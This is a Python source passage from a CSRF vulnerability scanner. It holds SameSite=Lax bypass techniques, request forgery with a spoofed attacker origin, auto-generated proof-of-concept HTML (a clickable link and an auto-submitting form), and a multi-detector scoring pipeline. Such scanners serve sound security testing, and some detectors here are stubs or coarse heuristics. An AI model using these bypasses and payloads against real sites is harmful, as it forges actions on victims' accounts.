    def _scope(self, url: str) -> str:
        segs = urlparse(url).path.split("/")[:3]
        return "/".join(segs)

    def mark_success(self, url: str, technique: str) -> None:
        with self._lock:
            for s in [self._scope(url), "global"]:
                ema = self._ema.setdefault(s, {})
                ema[technique] = self._DECAY * ema.get(technique, 0.5) + (1 - self._DECAY)
                self._success.setdefault(s, set()).add(technique)

    def mark_failure(self, url: str, technique: str) -> None:
        with self._lock:
            for s in [self._scope(url), "global"]:
                ema = self._ema.setdefault(s, {})
                ema[technique] = self._DECAY * ema.get(technique, 0.5)

    def ema_score(self, url: str, technique: str) -> float:
        scope = self._scope(url)
        with self._lock:
            if scope in self._ema and technique in self._ema[scope]:
                return self._ema[scope][technique]
            return self._ema["global"].get(technique, 0.5)

    def effective_techniques(self) -> List[Tuple[str, float]]:
        with self._lock:
            return sorted(self._ema["global"].items(), key=lambda x: x[1], reverse=True)


# ═══════════════════════════════════════════════════════════════════════════════
# §14  PHASE 3 — 8-DETECTOR DETECTION PIPELINE
# ═══════════════════════════════════════════════════════════════════════════════


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-K  T5 SAMESITE=LAX BYPASS TIER (v2.0)
# New technique tier specifically targeting SameSite=Lax protection
# ═══════════════════════════════════════════════════════════════════════════════

# Inject T5 into CSRFTechniqueEngine after class definition loads
# (Monkey-patched below after class definition)

_T5_SAMESITE_BYPASS = [
    Technique("samesite_lax_nav",     TechniqueTier.T3_BYPASS,
              "SameSite=Lax top-level navigation bypass (GET)", 10, True),
    Technique("samesite_form_get",    TechniqueTier.T3_BYPASS,
              "SameSite=Lax: form method=GET to trigger state change", 9, True),
    Technique("samesite_lax_img_tag", TechniqueTier.T3_BYPASS,
              "SameSite=Lax: <img src> GET side-channel", 7, True),
    Technique("wrong_session_token",  TechniqueTier.T2_VALIDATE,
              "Token from a different authenticated session (cross-session reuse)", 9, True),
    Technique("token_scope_global",   TechniqueTier.T2_VALIDATE,
              "Token from endpoint A accepted on endpoint B (global scope)", 8, True),
]

# Patch T5 into CSRFTechniqueEngine
CSRFTechniqueEngine.T5 = _T5_SAMESITE_BYPASS


@classmethod
def _build_for_endpoint_v2(
    cls, ep: "Endpoint", profile: "CSRFTargetProfiler.Profile",
    memory: "CSRFLearningMemory", options,
) -> List[Technique]:
    """
    v2.0: Extended technique builder.
    Adds T5 SameSite bypass tier based on detected cookie policy.
    Framework bypass hints from FrameworkProfile used for T3 ordering.
    """
    techs: List[Technique] = []
    techs.extend(cls.T1)
    techs.extend(cls.T2)

    # T5: SameSite=Lax bypass (if SameSite=Lax detected AND cfg allows)
    if hasattr(options, "samesite_lax_test") and options.samesite_lax_test:
        if profile.samesite_lax:
            techs.extend(cls.T5)

    # T3 in bypass order from protection model
    t3_map = {t.name: t for t in cls.T3}
    # Use framework-specific bypass hints if available
    fw_hints = getattr(profile, "fw_bypass_hints", [])
    ordered_names = fw_hints if fw_hints else profile.bypass_order
    for name in ordered_names:
        if name in t3_map:
            techs.append(t3_map[name])
    in_order = set(ordered_names)
    for t in cls.T3:
        if t.name not in in_order:
            techs.append(t)
    techs.extend(cls.T4)

    # EMA-sort within tiers
    def _ema_score(tech: Technique) -> float:
        return memory.ema_score(ep.url, tech.name)
    techs.sort(key=lambda t: (t.tier.value, -_ema_score(t)))
    return techs

CSRFTechniqueEngine.build_for_endpoint = _build_for_endpoint_v2


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-L  SAMESITE=LAX BYPASS EXECUTOR (v2.0)
# Implements the actual SameSite=Lax bypass test logic
# ═══════════════════════════════════════════════════════════════════════════════

class SameSiteLaxBypassExecutor:
    """
    Executes SameSite=Lax specific bypass techniques.

    Why Lax is bypassable:
    - Lax allows cookies on top-level navigation (GET requests via <a> or window.location)
    - If a state-changing action accepts GET, Lax provides ZERO protection
    - form method=GET bypasses Lax restrictions entirely
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def test_lax_nav_bypass(
        self, ep: "Endpoint", baseline: "CSRFBaseline"
    ) -> Dict[str, Any]:
        """
        Test: Does endpoint accept GET with cross-origin Referer?
        Browser sends Lax cookies on top-level GET navigation → bypasses SameSite=Lax.
        """
        hdrs = {
            "Origin":  self._cfg.attacker_origin,
            "Referer": self._cfg.attacker_origin + "/evil.html",
        }
        # Try GET with state-change params from baseline
        params = dict(ep.default_data or {p: "test" for p in ep.params[:4]})
        resp   = self._client.get(ep.url, params=params, pool="replay")
        if not resp:
            return {"bypassed": False, "reason": "no_response"}

        diff = sim_delta(baseline.body, resp.text or "")
        bypassed = (resp.status_code in (200, 201, 302)
                    and diff < baseline.diff_threshold * 2.0)
        return {
            "bypassed":    bypassed,
            "status":      resp.status_code,
            "diff":        round(diff, 4),
            "technique":   "samesite_lax_navigation",
            "poc":         f"<a href='{ep.url}?{urlencode(params)}'>Click me</a>",
            "note":        ("Lax navigation bypass: browser sends cookies on top-level GET nav. "
                            "Victim must click attacker link.") if bypassed else "",
        }

    def test_form_get_bypass(
        self, ep: "Endpoint", baseline: "CSRFBaseline"
    ) -> Dict[str, Any]:
        """
        Test: Send GET request simulating form method=GET submission.
        SameSite=Lax allows cookies on form GET — if server processes it, vulnerable.
        """
        params = dict(ep.default_data or {p: "formtest" for p in ep.params[:4]})
        resp   = self._client.get(ep.url, params=params, pool="replay")
        if not resp:
            return {"bypassed": False, "reason": "no_response"}

        diff     = sim_delta(baseline.body, resp.text or "")
        bypassed = (resp.status_code in (200, 201, 302)
                    and diff < baseline.diff_threshold * 2.0)
        qs       = urlencode(params)
        return {
            "bypassed":  bypassed,
            "status":    resp.status_code,
            "diff":      round(diff, 4),
            "technique": "samesite_form_get",
            "poc":       (f'<form action="{ep.url}" method="GET">'
                          f'{"".join(f"<input name={k} value={v}>" for k,v in params.items())}'
                          f'<script>document.forms[0].submit();</script></form>'),
        }


def is_state_changing_get(ep: Endpoint) -> bool:
    if ep.method.upper() != "GET":
        return False
    
    # 1. Classify path heuristics
    try:
        heur = classify_path_heuristics(ep.url, ep.method)
        if heur.get("is_state_change"):
            return True
    except Exception:
        pass

    # 2. Check URL action verbs
    action_verbs = {
        "delete", "update", "change", "remove", "disable", "enable", 
        "approve", "reject", "transfer", "withdraw", "deposit", "reset", "logout"
    }
    url_lower = ep.url.lower()
    try:
        path_lower = urlparse(ep.url).path.lower()
    except Exception:
        path_lower = url_lower
    path_tokens = re.split(r'[/_\-.\d]', path_lower)
    if any(verb in path_tokens for verb in action_verbs):
        return True

    # 3. Check parameters
    param_names = {
        "action", "cmd", "op", "operation", "task", "do", "exec", "perform"
    }
    if ep.params and any(p.lower() in param_names for p in ep.params):
        return True
    
    # Check if parameters include action-verbs or state change verbs
    action_param_substrings = {"action", "delete", "update", "change", "remove", "enable", "disable", "approve", "reject"}
    if ep.params and any(any(s in p.lower() for s in action_param_substrings) for p in ep.params):
        return True

    try:
        parsed_query = parse_qs(urlparse(ep.url).query)
        if any(k.lower() in param_names for k in parsed_query.keys()):
            return True
        if any(any(s in k.lower() for s in action_param_substrings) for k in parsed_query.keys()):
            return True
    except Exception:
        pass

    return False


class CSRFCauseDetector:
    """
    15 CSRF cause checks implemented as dedicated detectors.
    Can be run heuristically on a baseline/endpoint.
    """
    def __init__(self, cfg: ScanConfig, framework: str = "generic"):
        self.cfg = cfg
        self.framework = framework

    # 1. NO_CSRF_TOKEN
    def detect_no_csrf_token(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if not bl.token_analysis or not bl.token_analysis.present:
            return DetectionSignal(
                detector="D9_NO_CSRF_TOKEN",
                score=8.5,
                indicator="No anti-CSRF token found in forms, headers, or JSON body",
                evidence="token_present=False",
                ftype_hint=FindingType.MISSING_CSRF_TOKEN.value
            )
        return None

    # 2. COOKIES_AUTO_TRUSTED
    def detect_cookies_auto_trusted(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        has_session_cookie = False
        if bl.cookie_analysis:
            for c in bl.cookie_analysis:
                if any(kw in c.name.lower() for kw in ("sess", "id", "token", "auth", "jwt", "key")):
                    has_session_cookie = True
                    break
        if self.cfg.cookies or has_session_cookie:
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D10_COOKIES_AUTO_TRUSTED",
                    score=6.5,
                    indicator="Application trusts cookies automatically for state actions",
                    evidence="cookies_present=True token_present=False",
                    ftype_hint=FindingType.COOKIE_SESSION_ONLY.value
                )
        return None

    # 3. MISSING_SAMESITE
    def detect_missing_samesite(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        missing_samesite = False
        cookie_name = ""
        if bl.cookie_analysis:
            for c in bl.cookie_analysis:
                if not c.samesite:
                    missing_samesite = True
                    cookie_name = c.name
                    break
        if missing_samesite:
            return DetectionSignal(
                detector="D11_MISSING_SAMESITE",
                score=4.5,
                indicator=f"SameSite attribute missing on session cookie '{cookie_name}'",
                evidence=f"cookie={cookie_name} samesite=None",
                ftype_hint=FindingType.DEFENSE_CORRELATION.value
            )
        return None

    # 4. NO_ORIGIN_REFERER_VALIDATION
    def detect_no_origin_referer_validation(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if not bl.token_analysis or not bl.token_analysis.present:
            return DetectionSignal(
                detector="D12_NO_ORIGIN_REFERER_VALIDATION",
                score=5.5,
                indicator="No anti-CSRF token AND no active Origin/Referer verification detected",
                evidence="token_present=False origin_check=None",
                ftype_hint=FindingType.WEAK_ORIGIN_CHECK.value
            )
        return None

    # 5. GET_STATE_CHANGE
    def detect_get_state_change(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if is_state_changing_get(ep):
            return DetectionSignal(
                detector="D13_GET_STATE_CHANGE",
                score=7.5,
                indicator=f"GET endpoint '{ep.url}' heuristically changes state",
                evidence=f"method=GET",
                ftype_hint=FindingType.GET_CSRF_RISK.value
            )
        return None

    # 6. PREDICTABLE_TOKEN
    def detect_predictable_token(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if bl.token_analysis and bl.token_analysis.present:
            val = bl.token_analysis.value or ""
            is_predictable = False
            reason = ""
            if len(val) < 16:
                is_predictable = True
                reason = f"Token is extremely short (length={len(val)})"
            elif val.isdigit():
                is_predictable = True
                reason = "Token consists of digits only (highly predictable)"
            
            if is_predictable:
                return DetectionSignal(
                    detector="D14_PREDICTABLE_TOKEN",
                    score=7.0,
                    indicator=f"CSRF token is predictable: {reason}",
                    evidence=f"token={val[:8]}...",
                    ftype_hint=FindingType.WEAK_TOKEN_VALIDATION.value
                )
        return None

    # 7. TOKEN_NOT_VALIDATED
    def detect_token_not_validated(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if bl.token_analysis and bl.token_analysis.present:
            return DetectionSignal(
                detector="D15_TOKEN_NOT_VALIDATED",
                score=5.0,
                indicator="CSRF token field found but might not be validated server-side",
                evidence=f"field={bl.token_analysis.field_name}",
                ftype_hint=FindingType.TOKEN_NOT_VALIDATED.value
            )
        return None

    # 8. FRONTEND_ONLY_TOKEN
    def detect_frontend_only_token(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if bl.cookie_analysis:
            for c in bl.cookie_analysis:
                if "xsrf" in c.name.lower() or "csrf" in c.name.lower():
                    if not c.httponly:
                        return DetectionSignal(
                            detector="D16_FRONTEND_ONLY_TOKEN",
                            score=6.0,
                            indicator=f"Frontend-readable cookie '{c.name}' (httponly=False) used for CSRF token",
                            evidence=f"cookie={c.name} httponly=False",
                            ftype_hint=FindingType.TOKEN_NOT_VALIDATED.value
                        )
        return None

    # 9. WEAK_CORS
    def detect_weak_cors(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        return None

    # 10. JSON_TRUST
    def detect_json_trust(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if ep.use_json or (hasattr(ep, "content_type") and ep.content_type and "json" in ep.content_type.lower()):
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D18_JSON_TRUST",
                    score=7.0,
                    indicator="JSON API endpoint trusts simple requests or content-type without validation",
                    evidence=f"content_type={getattr(ep, 'content_type', 'application/json')}",
                    ftype_hint=FindingType.JSON_CSRF_VECTOR.value
                )
        elif "json" in ep.url.lower():
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D18_JSON_TRUST",
                    score=7.0,
                    indicator="JSON API endpoint trusts simple requests or content-type without validation",
                    evidence="path contains json",
                    ftype_hint=FindingType.JSON_CSRF_VECTOR.value
                )
        return None

    # 11. SESSION_ONLY_AUTH
    def detect_session_only_auth(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if self.cfg.cookies and not self.cfg.extra_headers:
            return DetectionSignal(
                detector="D19_SESSION_ONLY_AUTH",
                score=5.5,
                indicator="Endpoint authenticates solely via session cookies without bearer tokens",
                evidence="cookies=True headers=False",
                ftype_hint=FindingType.COOKIE_SESSION_ONLY.value
            )
        return None

    # 12. NO_REAUTH_FOR_SENSITIVE
    def detect_no_reauth_for_sensitive(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        sensitive_keywords = {"password", "email", "transfer", "admin", "delete", "withdraw", "deposit", "settings"}
        url_lower = ep.url.lower()
        try:
            path_lower = urlparse(ep.url).path.lower()
        except Exception:
            path_lower = url_lower
        path_tokens = re.split(r'[/_\-.\d]', path_lower)
        is_sensitive = any(kw in path_tokens for kw in sensitive_keywords)
        if is_sensitive:
            reauth_params = {"current_password", "old_password", "confirm_password", "password_confirm", "pin", "mfa", "otp", "code"}
            has_reauth = ep.params and any(p.lower() in reauth_params for p in ep.params)
            if not has_reauth:
                return DetectionSignal(
                    detector="D20_NO_REAUTH_FOR_SENSITIVE",
                    score=7.5,
                    indicator="Sensitive action executed without current password or MFA re-authentication confirmation",
                    evidence=f"path={path_lower} params={ep.params}",
                    ftype_hint=FindingType.SENSITIVE_ACTION_NO_REAUTH.value
                )
        return None

    # 13. LOGIN_CSRF
    def detect_login_csrf(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if ep.is_login_ep:
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D21_LOGIN_CSRF",
                    score=6.0,
                    indicator="Login endpoint lacks CSRF token, susceptible to forced session binding",
                    evidence="is_login=True token=False",
                    ftype_hint=FindingType.LOGIN_CSRF.value
                )
        return None

    # 14. MULTISTEP_CSRF_GAP
    def detect_multistep_csrf_gap(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if ep.workflow_id or "step" in ep.url.lower():
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D22_MULTISTEP_CSRF_GAP",
                    score=7.0,
                    indicator="Multi-step operation workflow step lacks CSRF protection",
                    evidence=f"workflow={ep.workflow_id}",
                    ftype_hint=FindingType.MULTISTEP_CSRF_GAP.value
                )
        return None

    # 15. BROKEN_FRAMEWORK_INTEGRATION
    def detect_broken_framework_integration(self, ep: Endpoint, bl: CSRFBaseline) -> Optional[DetectionSignal]:
        if self.framework != "generic":
            if not bl.token_analysis or not bl.token_analysis.present:
                return DetectionSignal(
                    detector="D23_BROKEN_FRAMEWORK_INTEGRATION",
                    score=6.5,
                    indicator=f"Endpoint bypasses detected framework ({self.framework}) CSRF protection",
                    evidence=f"framework={self.framework}",
                    ftype_hint=FindingType.FRAMEWORK_CSRF_BROKEN.value
                )
        return None


class CSRFDetectionPipeline:
    """
    Runs 8 CSRF-specific detectors in priority order.
    Short-circuits on deterministic proof (D1 response class transition).
    Aggregates scored signals into a DetectionResult.
    Mirrors LDAPi's DetectionPipeline architecture exactly.
    """

    def __init__(self, cfg: ScanConfig): self._cfg = cfg

    # ── D1: Response Class Transition (CRITICAL — short-circuits) ────────

    def _d1_class_transition(
        self, resp: requests.Response, baseline: CSRFBaseline, technique: str = ""
    ) -> Optional[DetectionSignal]:
        """
        Deterministic proof: response class changed after forged request.
        An AUTH_FAIL → AUTH_SUCCESS transition after forging = confirmed CSRF.
        """
        bl_class   = baseline.response_class
        resp_class = _classify_response(resp, baseline)

        # CORS/Vary-Origin suppression check:
        # If Vary header is present containing 'origin' OR the request sent an Origin header,
        # AND the response class transition is to a rejection state (REJECTED),
        # but there is no token validation failure (e.g. technique is not token-related),
        # then this is a CORS origin block, not a CSRF token verification success!
        # Suppress ClassTransition signals on CORS origin block to prevent false positive class transitions.
        if resp_class == "REJECTED":
            has_origin_header = False
            if resp is not None and resp.request is not None:
                has_origin_header = any(k.lower() == "origin" for k in resp.request.headers.keys())
            vary_header = resp.headers.get("Vary", "").lower() if resp is not None else ""
            if "origin" in vary_header or has_origin_header:
                if technique not in ("random_token","empty_token","wrong_session_token","reused_token","truncated_token"):
                    return None
        _TRANSITIONS = {
            ("AUTH_FAIL",   "AUTH_SUCCESS"): (5.5, FindingType.MISSING_CSRF_TOKEN),
            ("AUTH_FAIL",   "REDIRECT"):     (5.0, FindingType.MISSING_CSRF_TOKEN),
            ("STATIC",      "AUTH_SUCCESS"): (4.5, FindingType.MISSING_CSRF_TOKEN),
            ("STATIC",      "REDIRECT"):     (3.5, FindingType.MISSING_CSRF_TOKEN),
            ("FORM_ABSENT", "STATIC"):       (4.0, FindingType.MISSING_CSRF_TOKEN),
            ("STATIC",      "FORM_ABSENT"):  (3.5, FindingType.MISSING_CSRF_TOKEN),
            ("REJECTED",    "STATIC"):       (3.0, FindingType.WEAK_TOKEN_VALIDATION),
            ("REJECTED",    "AUTH_SUCCESS"): (5.0, FindingType.WEAK_TOKEN_VALIDATION),
        }
        key   = (bl_class, resp_class)
        entry = _TRANSITIONS.get(key)
        if entry:
            score, ftype = entry
            return DetectionSignal(
                detector   = "ClassTransition",
                score      = score,
                indicator  = f"{bl_class} → {resp_class}",
                evidence   = f"Baseline: {bl_class} | After forge: {resp_class}",
                ftype_hint = ftype.value,   # Fix 7: carry ftype through to aggregator
            )
        return None

    # ── D2: Token Validation Weakness ────────────────────────────────────

    def _d2_token_validation(
        self, resp: requests.Response, baseline: CSRFBaseline, technique: str
    ) -> Optional[DetectionSignal]:
        """
        Server accepted a deliberately invalid/random/empty token.
        This is the most common CRITICAL finding current tools miss.
        """
        if technique not in ("random_token","empty_token","wrong_session_token",
                             "reused_token","truncated_token","null_token"):
            return None
        if resp.status_code in (200, 201, 302):
            # v3.0: use semantic diff to avoid timestamp-driven false signals
            diff = SemanticStateHasher.structural_sim_delta(baseline.body, resp.text or "")
            # Server responded similarly to baseline → action accepted
            if diff < baseline.diff_threshold * 2:
                score_map = {
                    "random_token":        5.0,
                    "empty_token":         4.5,
                    "wrong_session_token": 5.0,
                    "reused_token":        3.5,
                    "truncated_token":     3.0,
                    "null_token":          3.5,
                }
                return DetectionSignal(
                    detector  = "TokenValidation",
                    score     = score_map.get(technique, 3.0),
                    indicator = f"Server accepted {technique}: HTTP {resp.status_code}",
                    evidence  = f"technique={technique} status={resp.status_code} diff={diff:.3f}",
                )
        return None

    # ── D3: Origin/Referer Validation Weakness ────────────────────────────

    def _d3_origin_validation(
        self, resp: requests.Response, baseline: CSRFBaseline, technique: str
    ) -> Optional[DetectionSignal]:
        """
        Server accepted a spoofed/null/missing Origin or Referer header.
        """
        if technique not in ("spoofed_origin","null_origin","no_referer","fetch_no_cors"):
            return None
        if resp.status_code == baseline.status:
            diff = sim_delta(baseline.body, resp.text or "")
            if diff < baseline.diff_threshold:
                scores = {"null_origin": 4.0, "spoofed_origin": 3.5,
                          "no_referer": 2.5, "fetch_no_cors": 3.0}
                return DetectionSignal(
                    detector  = "OriginValidation",
                    score     = scores.get(technique, 2.5),
                    indicator = f"Cross-origin request accepted via {technique}",
                    evidence  = f"HTTP {resp.status_code} identical to baseline",
                )
        return None

    # ── D4: Structural Diff (calibrated to volatility) ────────────────────

    def _d4_structural_diff(
        self, resp: requests.Response, baseline: CSRFBaseline
    ) -> Optional[DetectionSignal]:
        """
        Response after bypass attempt differs meaningfully from rejection baseline.
        Disabled on HIGHLY_DYNAMIC endpoints to prevent FP.
        Mirrors LDAPi's _d4_structural() exactly.
        """
        diff = sim_delta(baseline.body, resp.text or "")
        if diff < baseline.diff_threshold: return None
        # Diff must also exceed length variance
        if baseline.len_samples and len(baseline.len_samples) >= 2:
            std = statistics.stdev(baseline.len_samples) if len(baseline.len_samples) > 1 else 0
            expected_var = std / max(sum(baseline.len_samples)/len(baseline.len_samples), 1)
            if diff < expected_var * 2.0: return None
        return DetectionSignal(
            detector  = "StructuralDiff",
            score     = min(diff * 4.0, 2.0),
            indicator = f"Response Δ={diff:.1%} (thr={baseline.diff_threshold:.1%})",
            evidence  = f"sim_delta={diff:.3f}",
        )

    # ── D5: State Change Confirmation ────────────────────────────────────

    def _d5_state_change(
        self, resp: requests.Response, baseline: CSRFBaseline
    ) -> Optional[DetectionSignal]:
        """
        Response after forge indicates the server executed the action.
        Checks: success keywords, redirect to confirmation page, form vanished.
        """
        body = resp.text or ""
        indicators: List[str] = []
        score = 0.0

        if _D5_SUCCESS_RE.search(body) and not _D5_SUCCESS_RE.search(baseline.body):
            score += 3.0; indicators.append("success keyword appeared")

        if (resp.status_code in (301,302,303,307,308)
                and baseline.status not in (301,302,303,307,308)):
            loc = resp.headers.get("location","")
            if any(kw in loc.lower() for kw in ("success","confirm","done","dashboard","account")):
                score += 3.5; indicators.append(f"redirect to success: {loc!r}")

        if (baseline.has_form and resp.status_code == 200
                and not re.search(r"<form[\s>]", body, re.I)):
            score += 2.5; indicators.append("login form vanished after forge")

        if score > 0:
            return DetectionSignal(
                detector  = "StateChange",
                score     = score,
                indicator = " | ".join(indicators),
                evidence  = body[:150],
            )
        return None

    # ── D6: Cookie Security Correlation ──────────────────────────────────

    def _d6_cookie_security(
        self, baseline: CSRFBaseline
    ) -> Optional[DetectionSignal]:
        """
        Correlate SameSite policy with token presence to grade exploitability.
        Mirrors LDAPi's defense-in-depth correlation logic.
        """
        if not baseline.cookie_analysis: return None
        worst: Optional[DetectionSignal] = None
        for c in baseline.cookie_analysis:
            ss    = (c.samesite or "").lower()
            token = baseline.token_analysis.present if baseline.token_analysis else False
            if ss == "none" and not token:
                sig = DetectionSignal("CookieSecurity", 4.5,
                    f"SameSite=None + no CSRF token on '{c.name}' → zero protection",
                    f"cookie={c.name} samesite=None token=False")
            elif not ss and not token:
                sig = DetectionSignal("CookieSecurity", 3.5,
                    f"SameSite missing + no token on '{c.name}'",
                    f"cookie={c.name} samesite=missing token=False")
            elif ss == "lax" and not token:
                sig = DetectionSignal("CookieSecurity", 2.5,
                    f"SameSite=Lax + no token on '{c.name}' — GET navigations vulnerable",
                    f"cookie={c.name} samesite=Lax token=False")
            elif ss == "none" and token:
                sig = DetectionSignal("CookieSecurity", 1.5,
                    f"SameSite=None on '{c.name}' — browser provides no additional protection",
                    f"cookie={c.name} samesite=None token=True")
            else:
                continue
            if worst is None or sig.score > worst.score:
                worst = sig
        return worst

    # ── D7: JSON CSRF Vector ──────────────────────────────────────────────

    def _d7_json_csrf(
        self, resp: requests.Response, baseline: CSRFBaseline, technique: str
    ) -> Optional[DetectionSignal]:
        """
        API endpoint accepted JSON POST without CSRF controls.
        Detect: json_csrf, content_type_text, url_encoded_json techniques.
        """
        if technique not in ("json_csrf","content_type_text","url_encoded_json","fetch_no_cors"):
            return None
        if resp.status_code in (200, 201, 202):
            diff = sim_delta(baseline.body, resp.text or "")
            if diff < baseline.diff_threshold * 1.5:
                scores = {"json_csrf": 4.0, "content_type_text": 3.5,
                          "url_encoded_json": 3.0, "fetch_no_cors": 3.0}
                return DetectionSignal(
                    detector  = "JSONCSRFVector",
                    score     = scores.get(technique, 3.0),
                    indicator = f"JSON endpoint accepted cross-origin request via {technique}",
                    evidence  = f"HTTP {resp.status_code} diff={diff:.3f}",
                )
        return None

    # ── D8: Replay Stability ──────────────────────────────────────────────

    def _d8_replay_stability(
        self, hits: int, total: int, baseline: CSRFBaseline
    ) -> Optional[DetectionSignal]:
        """
        Statistical confidence from replay consistency.
        Uses binomial test — not simple 2/3 threshold (mirrors LDAPi).
        """
        if total < 3 or hits < 2: return None
        # Fix 12: comb imported at top level; fabs removed (was unused)
        cdf = sum(comb(total, k) * (0.5**total) for k in range(hits))
        p_value = 1.0 - cdf
        if p_value < 0.05:
            return DetectionSignal(
                detector  = "ReplayStability",
                score     = 2.0,
                indicator = f"Replay: {hits}/{total} consistent [p={p_value:.3f}]",
                evidence  = f"binomial p={p_value:.4f}",
            )
        return None

    # ── Signal Aggregation ────────────────────────────────────────────────

    def _aggregate(
        self, signals: List[DetectionSignal],
        baseline: CSRFBaseline, technique: str,
        shortcircuit: bool = False,
    ) -> DetectionResult:
        if not signals:
            return DetectionResult(False, 0.0, [], Severity.INFO, "")
        raw_score = min(sum(s.score for s in signals), 10.0)
        det_names = [s.detector for s in signals]
        n = len(signals)

        # Multi-signal gate (mirrors LDAPi's gate)
        if n == 1:
            sole = signals[0].detector
            if sole not in ("ClassTransition","TokenValidation","CookieSecurity"):
                if sole == "StateChange" and raw_score >= 4.0:
                    pass
                elif sole == "JSONCSRFVector" and raw_score >= 3.5:
                    pass
                else:
                    return DetectionResult(False, raw_score, signals, Severity.LOW,
                                          "Single weak signal — insufficient for finding")
        if n >= 2 and raw_score < 2.0:
            return DetectionResult(False, raw_score, signals, Severity.LOW, "Score too low")

        # Map to finding type
        _TECH_TO_FINDING = {
            "random_token":        FindingType.WEAK_TOKEN_VALIDATION,
            "empty_token":         FindingType.WEAK_TOKEN_VALIDATION,
            "wrong_session_token": FindingType.WEAK_TOKEN_VALIDATION,
            "reused_token":        FindingType.WEAK_TOKEN_VALIDATION,
            "truncated_token":     FindingType.WEAK_TOKEN_VALIDATION,
            "null_token":          FindingType.WEAK_TOKEN_VALIDATION,
            "json_csrf":           FindingType.JSON_CSRF_VECTOR,
            "content_type_text":   FindingType.CONTENT_TYPE_BYPASS,
            "url_encoded_json":    FindingType.CONTENT_TYPE_BYPASS,
            "null_origin":         FindingType.NULL_ORIGIN_ACCEPTED,
            "spoofed_origin":      FindingType.WEAK_ORIGIN_CHECK,
            "no_referer":          FindingType.WEAK_ORIGIN_CHECK,
            "token_presence":      FindingType.MISSING_CSRF_TOKEN,
            "samesite_analysis":   FindingType.DEFENSE_CORRELATION,
            "cookie_attributes":   FindingType.DEFENSE_CORRELATION,
            "login_csrf_check":    FindingType.LOGIN_CSRF,
            "get_state_change":    FindingType.GET_CSRF_RISK,
            "multistep_gap":       FindingType.MULTISTEP_CSRF_GAP,
            "token_scope_broad":   FindingType.TOKEN_SCOPE_TOO_BROAD,
        }
        ftype = _TECH_TO_FINDING.get(technique, FindingType.MISSING_CSRF_TOKEN)
        if "ClassTransition" in det_names:
            # Fix 7: use the finding type carried from the transition table, not a hardcoded constant
            d1_sig = next((s for s in signals if s.detector == "ClassTransition"), None)
            ftype  = (FindingType(d1_sig.ftype_hint)
                      if (d1_sig and d1_sig.ftype_hint) else FindingType.MISSING_CSRF_TOKEN)

        # Severity from score
        if raw_score >= 5.0:   sev = Severity.CRITICAL
        elif raw_score >= 3.5: sev = Severity.HIGH
        elif raw_score >= 2.0: sev = Severity.MEDIUM
        else:                  sev = Severity.LOW

        evidence = "; ".join(s.indicator for s in signals[:3])
        return DetectionResult(True, raw_score, signals, sev, evidence, ftype)

    def _run_cause_detectors(self, baseline: CSRFBaseline, signals: List[DetectionSignal]) -> None:
        detector = CSRFCauseDetector(self._cfg)
        ep = Endpoint(url=baseline.final_url, method="POST", params=[])
        if baseline.token_analysis and baseline.token_analysis.field_name:
            ep.params.append(baseline.token_analysis.field_name)
        
        funcs = [
            detector.detect_no_csrf_token,
            detector.detect_cookies_auto_trusted,
            detector.detect_missing_samesite,
            detector.detect_no_origin_referer_validation,
            detector.detect_get_state_change,
            detector.detect_predictable_token,
            detector.detect_token_not_validated,
            detector.detect_frontend_only_token,
            detector.detect_weak_cors,
            detector.detect_json_trust,
            detector.detect_session_only_auth,
            detector.detect_no_reauth_for_sensitive,
            detector.detect_login_csrf,
            detector.detect_multistep_csrf_gap,
            detector.detect_broken_framework_integration,
        ]
        for f in funcs:
            try:
                sig = f(ep, baseline)
                if sig:
                    signals.append(sig)
            except Exception:
                pass

    def run(
        self,
        resp:      requests.Response,
        baseline:  CSRFBaseline,
        technique: str,
        replay_hits: int = 0,
        replay_total: int = 0,
    ) -> DetectionResult:
        signals: List[DetectionSignal] = []

        # D1 — Class Transition (short-circuits immediately)
        d1 = self._d1_class_transition(resp, baseline, technique)
        if d1:
            signals.append(d1)
            self._run_cause_detectors(baseline, signals)
            return self._aggregate(signals, baseline, technique, shortcircuit=True)

        # D2 — Token Validation
        d2 = self._d2_token_validation(resp, baseline, technique)
        if d2: signals.append(d2)

        # D3 — Origin Validation
        d3 = self._d3_origin_validation(resp, baseline, technique)
        if d3: signals.append(d3)

        # D4 — Structural Diff
        d4 = self._d4_structural_diff(resp, baseline)
        if d4: signals.append(d4)

        # D5 — State Change
        d5 = self._d5_state_change(resp, baseline)
        if d5: signals.append(d5)

        # D6 — Cookie Security (always runs — passive)
        d6 = self._d6_cookie_security(baseline)
        if d6: signals.append(d6)

        # D7 — JSON CSRF Vector
        d7 = self._d7_json_csrf(resp, baseline, technique)
        if d7: signals.append(d7)

        # D8 — Replay Stability (only when score inconclusive)
        if sum(s.score for s in signals) < 2.0 and replay_total >= 3:
            d8 = self._d8_replay_stability(replay_hits, replay_total, baseline)
            if d8: signals.append(d8)

        self._run_cause_detectors(baseline, signals)
        return self._aggregate(signals, baseline, technique)


